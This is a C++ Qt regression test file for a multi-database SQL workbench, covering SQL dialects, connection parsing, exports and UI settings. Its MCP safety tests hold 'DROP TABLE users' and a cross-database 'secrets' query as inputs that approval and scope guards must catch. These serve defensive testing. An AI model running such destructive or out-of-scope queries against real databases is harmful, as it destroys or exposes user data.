        QVERIFY(quesail::shouldAbortSessionManagerRefresh(cancel));
    }

    // Group 5: Data Editor, Snippets & Navigator
    {
        QCOMPARE(quesail::buildSetNullColumnAssignmentSql(quesail::DatabaseKind::PostgreSQL, "deleted_at", true),
                 QStringLiteral("\"deleted_at\" = NULL"));
        QCOMPARE(quesail::buildSetNullColumnAssignmentSql(quesail::DatabaseKind::PostgreSQL, "id", false), QString());
        QCOMPARE(quesail::previewSerializedValueText(QByteArray("a:1:{s:1:\"k\";i:42;}")).left(16),
                 QStringLiteral("[PHP Serialized]"));
        quesail::QuerySnippetLibrary lib;
        quesail::QuerySnippet s1{"s1", "", "", "", "top_users", "", "SELECT 1;"};
        QVERIFY(quesail::upsertQuerySnippetInPlace(lib, s1));
        s1.sql = QStringLiteral("SELECT 2;");
        QVERIFY(quesail::upsertQuerySnippetInPlace(lib, s1));
        QCOMPARE(lib.snippets.size(), 1);
        QCOMPARE(lib.snippets.at(0).sql, QStringLiteral("SELECT 2;"));
        QCOMPARE(quesail::insertCatalogNodeIntoSortedList({"alpha", "zeta"}, "Beta", true),
                 QStringList({QStringLiteral("alpha"), QStringLiteral("Beta"), QStringLiteral("zeta")}));
        QVERIFY(!quesail::findNavigatorNodeIndexSafe({"public.a", "public.b"}, "public.missing").has_value());
    }

    // Group 6: Desktop Grid, Tabs & Settings
    {
        QCOMPARE(quesail::ui::normalizeCustomWorkspaceTabTitle("Analytics\nTab", "Fallback", 32),
                 QStringLiteral("AnalyticsTab"));
        QCOMPARE(quesail::ui::formatStickyDatabaseHeaderLabel("ProdPG", "app", "analytics"),
                 QStringLiteral("ProdPG / app / analytics"));
        const quesail::TableOverviewSortState sortSt{2, Qt::DescendingOrder};
        QCOMPARE(quesail::preserveTableOverviewSortOnRefresh(sortSt).sortColumn, 2);
    }
}

void WorkbenchRegressionTest::testSprintBUBugFixesAndRegressions() {
    // AI stream "Thinking..." never overwrites generated SQL; Responses API output_text extracted cleanly
    {
        QCOMPARE(quesail::mergeAiStreamChunkPreservingAnswer("SELECT * FROM users;", "Thinking..."),
                 QStringLiteral("SELECT * FROM users;"));
        QCOMPARE(quesail::mergeAiStreamChunkPreservingAnswer("SELECT 1", "Rest AI Error"),
                 QStringLiteral("SELECT 1"));
        QJsonObject respRoot;
        respRoot.insert("output", QJsonArray{QJsonObject{{"content", QJsonArray{QJsonObject{{"text", "SELECT 42;"}}}}}});
        QCOMPARE(quesail::extractOpenAiResponsesOutputText(respRoot), QStringLiteral("SELECT 42;"));
    }

    // MCP CTE reference is NOT falsely flagged as cross-DB; silent mode NEVER bypasses unsafe approval; passwordless check explicit
    {
        QString offending;
        QVERIFY(quesail::validateMcpQueryDatabaseScope(
            "WITH cte_orders AS (SELECT id FROM analytics.public.orders) SELECT cte_orders.id FROM cte_orders",
            "analytics", &offending));
        QVERIFY(!quesail::validateMcpQueryDatabaseScope("SELECT * FROM other_db.public.secrets", "analytics", &offending));
        QCOMPARE(offending, QStringLiteral("other_db"));
        QVERIFY(quesail::mcpSilentModeMustStillRequireApproval(true, true, "DROP TABLE users"));
        QVERIFY(quesail::isStrictlyReadOnlyMcpQueryToolCall("WITH t AS (SELECT 1) SELECT * FROM t;"));
        QVERIFY(!quesail::evaluateMcpConnectionAuthReadiness(quesail::DatabaseKind::MySQL, quesail::CredentialSource::SystemStore, false).ready);
        QVERIFY(quesail::evaluateMcpConnectionAuthReadiness(quesail::DatabaseKind::MySQL, quesail::CredentialSource::Passwordless, false).ready);
    }

    // Cross-schema CREATE TABLE rewrite, PG MERGE SET RHS-only alias, SQL Server BEGIN/END with nested CASE, Oracle RAW16 & SDE wrap
    {
        QCOMPARE(quesail::rewriteCreateTableDdlTargetSchema("CREATE TABLE [src_schema].[users] ([id] INT);", "tgt_schema", quesail::DatabaseKind::SQLServer),
                 QStringLiteral("CREATE TABLE [tgt_schema].[users] ([id] INT);"));
        const QString mergeSql = quesail::buildPostgresMergeIntoSql(
            "public.users", "t", "SELECT id, name FROM staging", "s", "t.id = s.id", {"t.name = s.name"});
        QVERIFY(mergeSql.contains("UPDATE SET name = s.name"));
        QVERIFY(!mergeSql.contains("SET t.name"));
        const QString tsqlBlock = "BEGIN IF 1=1 SELECT CASE WHEN x=1 THEN 1 ELSE 2 END; SELECT 99; END";
        QCOMPARE(quesail::findSqlServerBeginEndBlockEndOffset(tsqlBlock, 0), tsqlBlock.size());
        QVERIFY(quesail::hasCompletePostgresDollarQuotedBlock("DO $$ BEGIN RAISE NOTICE 'ok'; END $$;"));
        QCOMPARE(quesail::formatOracleRaw16Global(QByteArray::fromHex("00112233445566778899AABBCCDDEEFF"), true, false),
                 QStringLiteral("00112233-4455-6677-8899-aabbccddeeff"));
        QCOMPARE(quesail::buildOracleSafeSpatialColumnExpr("shape", "SDE.ST_GEOMETRY"),
                 QStringLiteral("SDE.ST_ASTEXT(\"shape\") AS \"shape\""));
        QCOMPARE(quesail::formatOracleDateTimeCopyLiteral("2026-05-01 12:30:00", false),
                 QStringLiteral("TO_DATE('2026-05-01 12:30:00', 'YYYY-MM-DD HH24:MI:SS')"));
    }

    // PG # password percent-encoding, MySQL socket URI, Cloud SQL instance target, SQL Server reserved [top] quoting
    {
        QVERIFY(!quesail::encodePostgresConnStringComponent("pass#word@1").contains('#'));
        const auto sock = quesail::parseMysqlSocketUri("mysql://root@localhost/app?socket=/var/run/mysqld/mysqld.sock");
        QVERIFY(sock.valid && sock.database == QStringLiteral("app"));
        QCOMPARE(sock.socketPath, QStringLiteral("/var/run/mysqld/mysqld.sock"));
        const auto csql = quesail::normalizeCloudSqlPostgresTarget("my-proj:us-central1:pg-main", 5432);
        QVERIFY(csql.valid && csql.isInstanceConnectionName && csql.instance == QStringLiteral("pg-main"));
        QCOMPARE(quesail::quoteSqlServerIdentifierAlways("top"), QStringLiteral("[top]"));
        QVERIFY(!quesail::diagnoseDockerPostgresConnectionError("connection refused", "localhost", 5432).isEmpty());
    }

    // Wide BIT(16) without 8-bit truncation, CASE WHEN partial row editability, PostGIS transform, toggle comments, UTF-8 BOM recovery
    {
        QCOMPARE(quesail::formatWideBitColumnValue(QByteArray("\x01\xFF", 2), 16),
                 QStringLiteral("b'0000000111111111'"));
        QCOMPARE(quesail::resolveUpdatableColumnsForQueryResult({"id", "name", "tier_label"}, {"id", "name"}, {QStringLiteral("tier_label")}),
                 QStringList({QStringLiteral("id"), QStringLiteral("name")}));
        QCOMPARE(quesail::buildPostGisTransformToWgs84Expr("geom", 32188),
                 QStringLiteral("ST_AsGeoJSON(ST_Transform(ST_SetSRID(\"geom\", 32188), 4326)) AS \"geom\""));
        QCOMPARE(quesail::toggleSqlLineComments("SELECT 1;\nSELECT 2;", true),
                 QStringLiteral("-- SELECT 1;\n-- SELECT 2;"));
        bool bom = false;
        QCOMPARE(quesail::decodeSavedSqlScriptSafely("\xEF\xBB\xBFSELECT '中文';\r\n", &bom),
                 QStringLiteral("SELECT '中文';\n"));
        QVERIFY(bom);
    }

    // Shift+Wheel horizontal scroll, HiDPI header height, projection order preserve & Sprint BU settings persistence
    {
        QCOMPARE(quesail::ui::resolveHorizontalWheelDelta(0, -120, Qt::ShiftModifier), -120);
        QVERIFY(quesail::ui::computeScaledGridHeaderHeightPx(14, 2.0, 1) >= 28);
        QCOMPARE(quesail::ui::preserveResultColumnDisplayOrder({"b", "a"}, {"a", "b", "c"}),
                 QStringList({QStringLiteral("b"), QStringLiteral("a"), QStringLiteral("c")}));

        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        ApplicationSettings s;
        s.detachResultsIntoSeparateWindow = true;
        s.alternatingPropertiesRowColors = false;
        s.sqlLineCommentInsertSpace = false;
        s.persistCustomKeymapAcrossSessions = false;
        saveApplicationSettings(dir.filePath("bu.json"), s);
        const auto r = loadApplicationSettings(dir.filePath("bu.json"));
        QVERIFY(r.detachResultsIntoSeparateWindow);
        QVERIFY(!r.alternatingPropertiesRowColors && !r.sqlLineCommentInsertSpace && !r.persistCustomKeymapAcrossSessions);
    }
}

void WorkbenchRegressionTest::testSprintBVFeatures() {
    // Group 1: PG17 MAINTAIN, PG default privileges FOR ROLE, MySQL object privileges, Oracle ANALYZE/Triggers/User, CockroachDB STORING
    {
        const QString pg17Grant = quesail::formatPostgresTablePrivilegeGrantDdl(
            "public", "orders", "maint_role", {"SELECT", "MAINTAIN"}, 17, false);
        QVERIFY(pg17Grant.contains("MAINTAIN") && pg17Grant.contains("\"public\".\"orders\""));
        const QString pg16Grant = quesail::formatPostgresTablePrivilegeGrantDdl(
            "public", "orders", "maint_role", {"SELECT", "MAINTAIN"}, 16, false);
        QVERIFY(!pg16Grant.contains("MAINTAIN") && pg16Grant.contains("SELECT"));

        const QString defPriv = quesail::formatPostgresDefaultPrivilegesDdl(
            "app_owner", "analytics", "TABLES", {"SELECT", "INSERT"}, "bi_reader");
        QVERIFY(defPriv.contains("FOR ROLE \"app_owner\"") && defPriv.contains("IN SCHEMA \"analytics\""));

        QVERIFY(quesail::buildMySqlObjectPrivilegesQuery("shop", "orders").contains("COLUMN_PRIVILEGES"));

        QVERIFY(quesail::buildOracleAnalyzeObjectSql("hr", "employees", false, true, 10)
                    .contains("DBMS_STATS.GATHER_TABLE_STATS"));
        QVERIFY(quesail::buildOracleTriggersMetadataSql("hr", "employees").contains("ALL_TRIGGERS"));
        QVERIFY(quesail::formatOracleTriggerCreateDdl(
                    "hr", "trg_audit", "\"HR\".\"TRG_AUDIT\" BEFORE INSERT ON \"HR\".\"EMPLOYEES\"",
                    "NEW.ID IS NULL", "BEGIN NULL; END;")
                    .contains("CREATE OR REPLACE TRIGGER"));

        quesail::OracleUserAlterSpec uSpec;
        uSpec.username = "app_user";
        uSpec.defaultTablespace = "USERS";
        uSpec.quotaTablespace = "USERS";
        uSpec.quotaSpec = "UNLIMITED";
        uSpec.changeAccountLock = true;
        uSpec.lockAccount = false;
        const QString alterUserSql = quesail::buildOracleAlterUserPreviewSql(uSpec);
        QVERIFY(alterUserSql.contains("ALTER USER \"app_user\"") && alterUserSql.contains("QUOTA UNLIMITED ON \"USERS\""));

        const auto crdbIdx = quesail::parseCockroachIndexStoringClause(
            "CREATE UNIQUE INDEX idx_orders_cust ON orders (customer_id) STORING (total_cents, status) WHERE deleted_at IS NULL;");
        QVERIFY(crdbIdx.unique && crdbIdx.storingColumns == QStringList({"total_cents", "status"}));
        QVERIFY(quesail::formatCockroachCreateIndexSql("orders", crdbIdx).contains("STORING (\"total_cents\", \"status\")"));
    }

    // Group 2: China DBs & Enterprise RDBMS
    {
        QVERIFY(quesail::isDamengLegacyV6Version("DM Database Server 6.02"));
        QVERIFY(quesail::buildDamengVersionAwareTablesSql("SYSDBA", "DM6").contains("SYSOBJECTS"));
        QVERIFY(quesail::buildDamengAccessibleSchemasSql().contains("TYPE$ = 'SCH'"));
        QVERIFY(quesail::buildDamengFastTableDdlFromColumns(
                    "OA", "USERS", {{"ID", "BIGINT"}, {"NAME", "VARCHAR(64)"}}, {"ID"})
                    .contains("PRIMARY KEY (\"ID\")"));
        QVERIFY(quesail::didDamengNativeExportSucceed(0, "成功终止导出，没有出现警告。", ""));

        QVERIFY(quesail::buildGaussDbMultiNodeJdbcParams(
                    {"10.0.0.1:26000", "10.0.0.2:26000"}, "appdb", true)
                    .contains("compatibleMode=M"));
        QVERIFY(quesail::buildHanaSortedTriggersSql("SAPABAP1").contains("ORDER BY TRIGGER_NAME ASC"));

        const auto fbEmbedded = quesail::buildFirebirdConnectionDsn(true, "", 0, "/var/data/app.fdb");
        QVERIFY(fbEmbedded.embedded && fbEmbedded.formattedDsn == QStringLiteral("/var/data/app.fdb"));
        const auto fbWinExt = quesail::buildFirebirdConnectionDsn(false, "10.0.0.5", 3050, "C:\\fb\\prod.fdb");
        QCOMPARE(fbWinExt.formattedDsn, QStringLiteral("10.0.0.5/3050:C:\\fb\\prod.fdb"));
    }

    // Group 3: Redis, MongoDB, Kafka, RabbitMQ, NATS, Nacos/Consul, ZooKeeper, TDengine, Doris, Trino, Ping, AWS SSO, SSH
    {
        const auto rPlan = quesail::planRedisHierarchicalScan("session", ":", 2);
        QVERIFY(rPlan.shouldLoadChildren && rPlan.matchPattern == QStringLiteral("session:*"));
        const auto hStep = quesail::buildRedisHScanNextStep("h:users", "42", "u_*", 100);
        QVERIFY(hStep.hasMore && hStep.commandArgs.contains("HSCAN"));
        QVERIFY(quesail::planRedisFuzzySearchScanStep("token", "17", 10, 500).shouldContinue);
        const auto rEp = quesail::resolveRedisEffectiveEndpoint("10.1.0.5", 6379, true, "127.0.0.1", 55123);
        QCOMPARE(rEp.second, 55123);
        QVERIFY(quesail::formatPortableRedisRestoreScript({{"k1", "v1\nline2"}}).contains("SET \"k1\""));

        QByteArray legacyUuidBytes = QByteArray::fromHex("00112233445566778899aabbccddeeff");
        QCOMPARE(quesail::formatMongoLegacyUuidBinarySubtype3(legacyUuidBytes),
                 QStringLiteral("33221100-5544-7766-8899-aabbccddeeff"));
        const auto mUri = quesail::parseDetailedMongoConnectionUri(
            "mongodb://db1.internal:27017,db2.internal:27017/orders?replicaSet=rs0&authSource=admin&tls=true");
        QVERIFY(mUri.valid && mUri.hosts.size() == 2 && mUri.replicaSet == QStringLiteral("rs0") && mUri.tls);
        const auto projected = quesail::projectMongoDocumentFieldsForExport(
            {QJsonObject{{"_id", "1"}, {"name", "Alice"}, {"secret", "hide"}}}, {"_id", "name"});
        QVERIFY(projected.size() == 1 && projected.first().contains("name") && !projected.first().contains("secret"));
        QVERIFY(quesail::mongoCompatibilityProfileForVersion(4, 0).legacyWireMode);

        const auto msk = quesail::buildKafkaAwsMskIamConfig("us-east-1", "prod-profile");
        QVERIFY(msk.valid && msk.saslMechanism == QStringLiteral("AWS_MSK_IAM"));
        const QJsonArray groupsJson{QJsonObject{
            {"groupId", "cg-orders"}, {"members", 3},
            {"topics", QJsonArray{QJsonObject{{"topic", "orders.v1"}, {"lag", 42}}}}
        }};
        const auto cgSummary = quesail::aggregateKafkaTopicConsumerGroups(groupsJson, "orders.v1");
        QVERIFY(cgSummary.size() == 1 && cgSummary.first().totalLag == 42);
        QCOMPARE(quesail::clampKafkaBootstrapTimeoutMs(100), 3000);

        quesail::RabbitMqAmqpProperties amqp;
        amqp.contentType = "application/json";
        amqp.deliveryMode = 2;
        amqp.expirationMs = "60000";
        const auto amqpBack = quesail::parseRabbitMqAmqpProperties(quesail::serializeRabbitMqAmqpProperties(amqp));
        QCOMPARE(amqpBack.contentType, QStringLiteral("application/json"));
        QCOMPARE(amqpBack.deliveryMode, 2);

        quesail::NatsPublishSpec natsSpec;
        natsSpec.subject = "orders.created";
        natsSpec.payload = QByteArray("{\"id\":1}");
        natsSpec.headers = {{"Nats-Msg-Id", "msg-1"}};
        QVERIFY(quesail::formatNatsProtocolCommand(natsSpec).startsWith("HPUB orders.created "));

        QJsonValue structured;
        QVERIFY(quesail::extractStructuredJsonPayload("Result: {\"ok\":true}", &structured));
        QVERIFY(structured.isObject() && structured.toObject().value("ok").toBool());
        QVERIFY(quesail::extractConsulStructuredJsonPayload("[\"node1\"]", &structured) && structured.isArray());

        const auto zkTune = quesail::normalizeZooKeeperConnectionTuning(2000, 1000, true);
        QVERIFY(zkTune.sessionTimeoutMs >= 4000 && zkTune.lazyLoadChildren);

        const auto td2 = quesail::resolveTdengineRestEndpointCompat("2.6.0.18", "metrics");
        QVERIFY(td2.isLegacyV2 && !td2.requiresDatabaseInUrl);
        QVERIFY(quesail::olapMysqlCompatProfile(quesail::DatabaseKind::StarRocks, "2.5.4").legacyHandshake);
        QVERIFY(quesail::buildDorisUsersAndGrantsCatalogSql().contains("GRANTS"));
        QCOMPARE(quesail::formatDorisExternalCatalogTableRef("iceberg_ctl", "dw", "events"),
                 QStringLiteral("`iceberg_ctl`.`dw`.`events`"));
        QCOMPARE(quesail::parseDorisMultiColumnUniqueKey("CREATE TABLE t (a INT, b INT) UNIQUE KEY(`a`, `b`);"),
                 QStringList({"a", "b"}));

        QCOMPARE(quesail::buildTrinoUseCatalogSchemaSql("hive", "analytics"),
                 QStringLiteral("USE \"hive\".\"analytics\";"));
        QCOMPARE(quesail::keepAlivePingQueryForKind(quesail::DatabaseKind::Oracle), QStringLiteral("SELECT 1 FROM DUAL"));
        QVERIFY(quesail::evaluateAwsSsoGetRoleCredentialsResult(0, "request timed out", 2000).timedOut);

        const auto keyCheck = quesail::validateSshPrivateKeyContent(
            "-----BEGIN OPENSSH PRIVATE KEY-----\nbcrypt\n-----END OPENSSH PRIVATE KEY-----", false);
        QVERIFY(!keyCheck.valid && keyCheck.requiresPassphrase);
        QVERIFY(quesail::isSshAgentSocketUsable("/tmp/ssh-agent.sock", false));
        QCOMPARE(quesail::normalizeSshTunnelBindHost("localhost", true), QStringLiteral("127.0.0.1"));
    }

    // Group 4: Backup/Export/Grid/Editor/Bookmarks/Tabs & 5 Settings Round-Trip
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const auto preflight = quesail::validateAndPrepareBackupTarget(
            quesail::DatabaseKind::PostgreSQL, dir.filePath("sub/dump.sql"), "", true);
        QVERIFY(preflight.ready && preflight.createdMissingDirectory);
        QVERIFY(quesail::buildOptimizedMySqlDumpArgs("appdb", {"users"}, true, true, true, true)
                    .contains("--single-transaction"));

        const auto sqlExport = quesail::buildSingleTableSqlExport(
            quesail::DatabaseKind::MySQL,
            "CREATE TABLE `users` (`id` INT NOT NULL, `name` VARCHAR(50), PRIMARY KEY (`id`))",
            "users", {"id", "name"}, {{1, "Alice"}},
            {true, true, false, true});
        QVERIFY(sqlExport.contains("DROP TABLE IF EXISTS `users`") && !sqlExport.contains("PRIMARY KEY") &&
                sqlExport.contains("INSERT INTO `users`"));

        const auto dupGroups = quesail::findDuplicateGroupsInGrid(
            {{"alice@a.com"}, {"bob@b.com"}, {"alice@a.com"}}, {0});
        QVERIFY(dupGroups.size() == 1 && dupGroups.first().count == 2);

        int ns = 0, ne = 0;
        QCOMPARE(quesail::duplicateEditorSelectionOrLine("SELECT 1\nSELECT 2", 0, 0, &ns, &ne),
                 QStringLiteral("SELECT 1\nSELECT 1\nSELECT 2"));
        QCOMPARE(quesail::trimTrailingSpacesPerLine("SELECT 1   \n  FROM dual\t "),
                 QStringLiteral("SELECT 1\n  FROM dual"));
        QCOMPARE(quesail::sanitizePlainTextForClipboardCopy("SELECT\u00A01\r\nFROM dual\u200B"),
                 QStringLiteral("SELECT 1\nFROM dual"));
        QCOMPARE(quesail::transformTextForAdvancedPaste("a\nb\nc", quesail::AdvancedPasteMode::SqlInClause),
                 QStringLiteral("('a', 'b', 'c')"));
        QCOMPARE(quesail::computeRoutineEditorNextLineIndent("  BEGIN", 4), QStringLiteral("      "));
        QVERIFY(!quesail::redoShortcutsForPreset("default", true).isEmpty());
        QVERIFY(!quesail::redoShortcutsForPreset("default", false).isEmpty());

        const QVector<quesail::NavigatorBookmark> bms = {
            {"1", "c1", "db1", "public", "orders", "TABLE", "Daily Orders", true},
            {"2", "c1", "db1", "public", "old_tmp", "TABLE", "Old Temp", false},
        };
        QCOMPARE(quesail::filterNavigatorBookmarks(bms, "orders", true).size(), 1);
        QCOMPARE(quesail::pruneStaleNavigatorBookmarks(bms, {"c1/db1/public/orders"}).size(), 1);
        const auto vfolders = quesail::groupTablesIntoVirtualFolders(
            {"ord_items", "ord_headers", "users"}, {}, true);
        QCOMPARE(vfolders.size(), 2);
        QCOMPARE(quesail::filterObjectOverviewRows(
                     {{"users", "TABLE", "InnoDB", 100, "accounts"}, {"v_users", "VIEW", "", -1, ""}},
                     "users", "VIEW").size(),
                 1);

        const auto reordered = quesail::ui::reorderPinnedResultTabs({
            {"t1", "Res 1", false}, {"t2", "Res 2", true}, {"t3", "Res 3", false}
        });
        QCOMPARE(reordered.first().tabId, QStringLiteral("t2"));
        QCOMPARE(quesail::ui::closableResultTabIds(reordered, "t1"), QStringList({QStringLiteral("t3")}));
        QCOMPARE(quesail::ui::defaultDraftExtensionForTabKind("procedure"), QStringLiteral(".proc.sql"));
        QHash<QString, quesail::ui::SchemaTabViewState> schemaCache;
        schemaCache.insert("public", {"public", {"users", "orders"}, "us", 12});
        QCOMPARE(quesail::ui::restoreSchemaTabViewStateAfterChildTab(schemaCache, "PUBLIC").scrollRow, 12);

        ApplicationSettings s;
        s.showIndentationGuides = true;
        s.showGutterExecutionStatus = false;
        s.rememberWindowSize = false;
        s.compactCollapsedSidebar = false;
        s.nonBlockingMqttSubscriptionEditor = false;
        saveApplicationSettings(dir.filePath("bv.json"), s);
        const auto r = loadApplicationSettings(dir.filePath("bv.json"));
        QVERIFY(r.showIndentationGuides);
        QVERIFY(!r.showGutterExecutionStatus && !r.rememberWindowSize &&
                !r.compactCollapsedSidebar && !r.nonBlockingMqttSubscriptionEditor);
    }
}

void WorkbenchRegressionTest::testSprintBVBugFixesAndRegressions() {
    // PG connection limit -1, MySQL GRANT EXECUTE parsing, MariaDB catalog fallback, generated col/CHECK charset/float default
    {
        QCOMPARE(quesail::formatPostgresRoleConnectionLimitClause(-1), QStringLiteral("CONNECTION LIMIT -1"));
        const auto routineGrant = quesail::parseMySqlGrantStatementSafe(
            "GRANT EXECUTE ON PROCEDURE `app`.`sp_sync` TO 'svc'@'%';");
        QVERIFY(routineGrant.isRoutineGrant && routineGrant.objectType == QStringLiteral("PROCEDURE") &&
                routineGrant.privileges == QStringList({QStringLiteral("EXECUTE")}));
        QVERIFY(quesail::buildMariaDbCatalogPrivilegesFallbackSql(true).contains("SCHEMA_PRIVILEGES"));
        QCOMPARE(quesail::formatMySqlGeneratedColumnExpression("((price * qty))", false),
                 QStringLiteral("GENERATED ALWAYS AS (price * qty) VIRTUAL"));
        QCOMPARE(quesail::normalizeMySqlCheckConstraintExpression("(`status` in (_utf8mb4'open', _utf8mb4'closed'))"),
                 QStringLiteral("(`status` in ('open', 'closed'))"));
        QCOMPARE(quesail::formatFloatDefaultLiteralExact("3.1415926535"), QStringLiteral("3.1415926535"));
        QCOMPARE(quesail::buildBatchDropTablesSql(quesail::DatabaseKind::PostgreSQL, "public", {"t1", "t2"}, true, true).size(), 2);
    }

    // Oracle view vs table resolution, ZHS16GBK diagnostic, OceanBase Oracle partitions, Redshift svv_table_info fallback, PG deduplication & case-insensitive existence
    {
        QVERIFY(quesail::buildOracleObjectTypeResolveSql("HR", "V_EMP").contains("ALL_OBJECTS"));
        QCOMPARE(quesail::resolveOracleDdlObjectType("VIEW"), QStringLiteral("VIEW"));
        QCOMPARE(quesail::formatOracleTemporalExportLiteral("DATE", "2026-04-12T08:30:00Z", true),
                 QStringLiteral("TO_DATE('2026-04-12 08:30:00', 'YYYY-MM-DD HH24:MI:SS')"));
        QVERIFY(quesail::diagnoseOracleCharsetOrEmptyCatalog("Unsupported character set ZHS16GBK").contains("orai18n"));
        QVERIFY(quesail::buildOceanBaseOraclePartitionsSql("HR", "SALES", true).contains("USER_TAB_PARTITIONS"));
        QVERIFY(quesail::isRedshiftSvvTableInfoPermissionError("ERROR: permission denied for relation svv_table_info"));
        QVERIFY(quesail::buildRedshiftTableInfoFallbackSql("public").contains("pg_catalog.pg_class"));

        quesail::MetadataObject a; a.schema = "public"; a.kind = "table"; a.name = "Users";
        const auto deduped = quesail::deduplicatePostgresCatalogObjects({a, a});
        QCOMPARE(deduped.size(), 1);
        QVERIFY(quesail::catalogObjectExistsNormalized(deduped, "", "\"public\".\"users\"", "table"));
        QVERIFY(quesail::buildEdbCompatibleFunctionsCatalogSql("public", 14).contains("prokind"));
        QVERIFY(quesail::isValidPostgresDefaultPrivilegesDdl("ALTER DEFAULT PRIVILEGES IN SCHEMA app GRANT SELECT ON TABLES TO ro;"));
        QVERIFY(quesail::shouldSkipImplicitTransactionOpen(quesail::DatabaseKind::Dameng, "/* read */ SELECT COUNT(*) FROM t"));
        QVERIFY(quesail::rewriteSelectRowLimitForDialect(quesail::DatabaseKind::Teradata, "SELECT * FROM emp LIMIT 50;", 50)
                    .startsWith("SELECT TOP 50 "));
    }

    // China DBs, Enterprise RDBMS, Redis/TongRDS, Mongo, Trino, SSL/URL, Backup/CSV/Dump/Filter/Duration/Dialog
    {
        QVERIFY(quesail::isDamengDbmsMetadataPermissionError("-5504: 没有权限执行 DBMS_METADATA"));
        QVERIFY(quesail::buildDamengTriggerDictionaryFallbackSql("SYSDBA", "TRG1").contains("ALL_TRIGGERS"));
        QVERIFY(quesail::buildDamengTableAndColumnCommentsFallbackSql("SYSDBA", "T1", false).contains("ALL_COL_COMMENTS"));
        QVERIFY(quesail::buildGaussDbColumnMetadataFallbackSql("public", "orders").contains("format_type"));
        QVERIFY(!quesail::buildGaussDbColumnMetadataFallbackSql("public", "orders").contains("udt_name"));
        QVERIFY(quesail::buildKingbaseTableAndColumnCommentsSql("public", "orders", true).contains("sys_catalog"));
        QVERIFY(quesail::buildChineseRdbmsAlterColumnSql(
                    quesail::DatabaseKind::Dameng, "OA", "T", "C", "VARCHAR2(128)", false)
                    .contains("MODIFY (\"C\" VARCHAR2(128) NOT NULL)"));
        QVERIFY(quesail::formatStoredProcedureCallSql(quesail::DatabaseKind::Oracle, "HR", "P_SYNC", {"1"}).contains("BEGIN"));
        QVERIFY(quesail::buildGBase8aProceduresCatalogSql("app").contains("ROUTINE_TYPE = 'PROCEDURE'"));
        QCOMPARE(quesail::normalizeHanaEditionName("   "), QStringLiteral("Standard"));
        QVERIFY(quesail::applyFirebird25RowLimitGuard("SELECT * FROM BIG_TBL", 200, "2.5.9").startsWith("SELECT FIRST 200 "));
        QVERIFY(quesail::detectInterSystemsCompatibility("Cache for UNIX 2016.2").isCacheLegacy);
        QVERIFY(quesail::buildDb2DirectCatalogSearchSql("DB2INST1", "CALC", true).contains("SYSCAT.ROUTINES"));

        QVERIFY(quesail::isRedisGetRangeOutOfBoundsError("ERR 0-65536 is out of bounds"));
        QCOMPARE(quesail::buildRedisBoundedStringPreviewCommand("k", 12, 65536),
                 QStringList({"GETRANGE", "k", "0", "11"}));
        QVERIFY(quesail::isRedisClientSetNameUnsupportedError("ERR unknown command `CLIENT SETNAME`"));

        const auto mongo34 = quesail::analyzeMongoShellStatement("db.logs.createIndexes([{a:1}])", 3, 4);
        QVERIFY(mongo34.recognized && mongo34.normalizedCommand == QStringLiteral("createIndex"));
        const auto trinoErr = quesail::extractTrinoJsonResponseError(
            "{\"error\":{\"errorCode\":1,\"errorName\":\"SYNTAX_ERROR\",\"message\":\"line 1:1: mismatched input\"}}");
        QVERIFY(trinoErr.hasError && trinoErr.errorName == QStringLiteral("SYNTAX_ERROR"));

        QVERIFY(!quesail::normalizeMariaDb106SslOptions("10.6.18-MariaDB", "trust", true).isEmpty());
        const auto mysqlUrl = quesail::parseMySqlConnectionUrlSafe("jdbc:mysql://db.example.com:3307/app?useSSL=false&password=omit");
        QVERIFY(mysqlUrl.valid && mysqlUrl.port == 3307 && !mysqlUrl.queryParams.contains("password"));
        QCOMPARE(quesail::normalizeRemoteSqlitePathOverSsh("C:\\var\\lib\\app.db"), QStringLiteral("C:/var/lib/app.db"));

        QVERIFY(quesail::isBackupProcessPotentiallyStuck(200, 180));
        QVERIFY(!quesail::shouldPrefixSpreadsheetFormulaGuard("2026-04-12 08:30:00"));
        QVERIFY(quesail::shouldPrefixSpreadsheetFormulaGuard("=SUM(A1:A2)"));
        QCOMPARE(quesail::escapeMySqlCopyAsSqlLiteral("C:\\dir\\o'reilly"), QStringLiteral("'C:\\\\dir\\\\o\\'reilly'"));
        QVERIFY(!quesail::verifyNonEmptyCsvExportPayload("", 3, 1));
        QCOMPARE(quesail::splitResilientDumpSqlStatements(
                     QString(QChar(0xFEFF)) + QStringLiteral("DELIMITER $$\nCREATE PROCEDURE p() BEGIN SELECT 1; END$$\nDELIMITER ;\nSELECT 2;")).size(),
                 2);
        QCOMPARE(QString::fromUtf8(quesail::normalizeNavicatConnectionFileContent("\xEF\xBB\xBF  <Connections></Connections>")),
                 QStringLiteral("<Connections></Connections>"));

        const QByteArray uuidBytes = QByteArray::fromHex("00112233445566778899aabbccddeeff");
        QCOMPARE(quesail::ui::formatBinary16AsUuidIfApplicable(uuidBytes, "binary(16)", true),
                 QStringLiteral("00112233-4455-6677-8899-aabbccddeeff"));
        QCOMPARE(quesail::ui::findTextInResultGridByColumnIndex({"id", "id"}, {{10, 42}}, "42").size(), 1);
        QCOMPARE(quesail::formatResultFilterValueLiteral("0000000", "varchar(16)"), QStringLiteral("'0000000'"));
        QCOMPARE(quesail::formatSqlDurationValue(QStringLiteral("-12:34:56"), "time"), QStringLiteral("-12:34:56"));
        QVERIFY(!quesail::shouldShowErrorDialogMessage("   "));
        QVERIFY(quesail::shouldClearLoadingSpinnerAfterTimeout(true, true, false, false));
        QVERIFY(!quesail::canManageServerConnections("viewer", false));
        QVERIFY(!quesail::canAccessSharedServerSavedCredentials("user_a", "user_b", true));
    }
}

void WorkbenchRegressionTest::testSprintBWFeatures() {
    // Group 1: ClickHouse, DuckDB 2.0, libSQL/SQLite, Redshift, Snowflake, Hive, Databricks, InfluxDB
    {
        QCOMPARE(quesail::formatClickHouseDateTimeNormalized("2026-04-12T08:30:00Z", "Nullable(DateTime)"),
                 QStringLiteral("2026-04-12 08:30:00"));
        QCOMPARE(quesail::formatClickHouseUnsignedIntNormalized(QVariant::fromValue<qulonglong>(18446744073709551615ULL), "UInt64"),
                 QStringLiteral("18446744073709551615"));
        QVERIFY(quesail::formatClickHouseComplexValueForDisplay(QJsonObject{{"k", "v"}}, "Map(String, String)").contains("\"k\""));
        QCOMPARE(quesail::formatClickHouseDateTime64Exact("2026-04-12T08:30:00.123456Z", 3),
                 QStringLiteral("2026-04-12 08:30:00.123"));
